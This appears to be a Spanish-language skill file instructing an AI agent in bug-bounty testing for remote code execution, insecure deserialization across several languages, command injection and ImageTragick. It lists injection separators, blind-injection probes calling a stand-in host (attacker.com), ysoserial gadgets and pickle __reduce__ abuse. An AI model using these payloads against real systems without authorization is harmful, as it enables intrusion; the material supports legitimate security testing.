---
name: bug-bounty-rce-deserial
cwe: [CWE-94]
description: IdentificaciÃ³n y explotaciÃ³n de Remote Code Execution (RCE), Insecure Deserialization (Java, PHP, Python, Node.js, Ruby), Command Injection y vulnerabilidades de procesamiento de archivos (ImageTragick).
---

# Skill: Remote Code Execution (RCE) & Deserialization

Esta habilidad capacita al agente para auditar aplicaciones web y servicios backend en bÃºsqueda de fallos crÃ­ticos de EjecuciÃ³n Remota de CÃ³digo (RCE), deserializaciÃ³n insegura de objetos y sanitizaciÃ³n deficiente en llamadas a shell del sistema operativo (`exec`, `system`, `popen`, `child_process.exec`).

## ðŸ“Œ Vectores Principales de RCE

### 1. InyecciÃ³n de Comandos del Sistema Operativo (OS Command Injection)
- **Caracteres de separaciÃ³n de comandos**: `;`, `|`, `||`, `&`, `&&`, `%0a` (newline), `` `command` ``, `$(command)`.
- **InyecciÃ³n Ciega (Blind Command Injection)**:
  - Verificar latencia: `| sleep 10`
  - Provocar consulta DNS: `| nslookup attacker.com` / `| ping -c 4 attacker.com`

### 2. DeserializaciÃ³n Insegura por Lenguaje
- **Java**:
  - Magic bytes: `rO0` (en Base64) / `AC ED 00 05` (Hex).
  - Gadgets conocidos: CommonsCollections, Spring, Groovy (Uso de `ysoserial`).
- **PHP**:
  - Funciones `unserialize()`. Formato string: `O:8:"User":2:{s:4:"name";...}`.
  - Abuso de Magic Methods (`__wakeup`, `__destruct`, `__toString`).
- **Python**:
  - `pickle.loads()`, `yaml.unsafe_load()`.
  - CreaciÃ³n de clases custom con el mÃ©todo `__reduce__` para ejecutar `os.system()`.
- **Node.js**:
  - `node-serialize` (`unserialize()`), `js-yaml` (versiones obsoletas).

### 3. Procesamiento Inseguro de Archivos (ImageTragick / File Parsing)
- **CVE-2016-3714 (ImageTragick)**: Archivos `.mvg`, `.svg` o `.png` manipulados enviados a librerÃ­as ImageMagick desactualizadas.

---

## ðŸ“š Matriz de Vectores y Case Studies

Consulta la lista de gadgets y casos histÃ³ricos en:
[rce-vector-matrix.md](file:///C:/Users/logir/.gemini/antigravity-ide/scratch/bug-bounty-skills/skills/bug-bounty-rce-deserial/references/rce-vector-matrix.md)
